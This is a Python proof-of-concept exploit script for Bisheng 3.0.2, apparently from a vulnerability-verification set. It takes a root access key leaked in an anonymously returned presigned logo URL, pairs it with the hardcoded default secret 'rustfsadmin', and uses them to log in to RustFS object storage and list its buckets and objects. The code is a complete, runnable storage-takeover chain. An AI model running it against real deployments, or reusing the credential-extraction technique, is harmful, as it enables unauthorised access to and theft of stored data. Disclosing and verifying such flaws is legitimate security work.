# -*- coding: utf-8 -*-
"""exp_v6_rustfs_root.py -- vuln-6: RustFS root credential disclosure leads to object storage takeover
=====================================================================
Location: bisheng/core/storage/minio/minio_storage.py:get_share_link_sync (presigned_get_object)
          bisheng/common/services/base.py:get_logo_share_link_async (7-day presign)
Issue: the logo presigned URL is signed by the object-storage **root account** rustfsadmin
       (default password rustfsadmin); an anonymous visitor obtains the AK from
       /api/v3/assistant/info (X-Amz-Credential=rustfsadmin), and with the default SK the
       root AK is enough to take over RustFS completely (list / read / write / delete any
       bucket and object).
Verdict criteria:
  1) the root AK (rustfsadmin) is extracted from the anonymously leaked logo URL
  2) the AK plus the default SK connect to RustFS (:9000) and list_buckets succeeds (takeover)
"""
import json
import re
import sys

from exp_common import API_V3, api_get, banner, ensure_service, verdict

ASSISTANT_ID = "0f95440431774f24a978a19eaaccda74"
RUSTFS_ENDPOINT = "127.0.0.1:9000"


def main():
    banner("Bisheng 3.0.2 vulnerability #6: RustFS root credential disclosure -> object storage takeover")
    print("Location: minio_storage.py get_share_link_sync (root AK signs the 7-day presigned URL)")
    if not ensure_service():
        sys.exit("[!] target bisheng service is unavailable")

    # 1) fetch the logo presigned URL anonymously (same entry point as vuln-5)
    code, data = api_get("/assistant/info/" + ASSISTANT_ID, token=None, base=API_V3)
    info = (data or {}).get("data") if isinstance(data, dict) else None
    logo_url = (info or {}).get("logo", "")
    print("[1] anonymous fetch of the logo presigned URL -> HTTP", code)
    m = re.search(r"X-Amz-Credential=([^&]+)", logo_url)
    ak = m.group(1).split("%2F")[0] if m else ""
    print("    extracted root AK:", ak)

    # 2) root AK + default SK connect straight to RustFS and take over the object storage
    takeover = False
    buckets, objs = [], []
    if ak:
        try:
            from minio import Minio
            client = Minio(RUSTFS_ENDPOINT, access_key=ak, secret_key="rustfsadmin", secure=False)
            buckets = [b.name for b in client.list_buckets()]
            print("[2] root AK/SK direct connection to RustFS -> list_buckets:", buckets)
            for b in buckets:
                for i, o in enumerate(client.list_objects(b)):
                    objs.append("%s/%s" % (b, o.object_name))
                    if i >= 7:
                        break
            takeover = len(buckets) > 0
            if objs:
                print("    enumerable objects (excerpt):", objs[:8])
        except Exception as e:
            print("[!] takeover error:", type(e).__name__, e)

    results = {
        "root AK extracted from the anonymously leaked URL (rustfsadmin)": bool(ak),
        "root AK + default SK list_buckets succeeded (storage takeover)": takeover,
    }
    verdict(results)


if __name__ == "__main__":
    main()
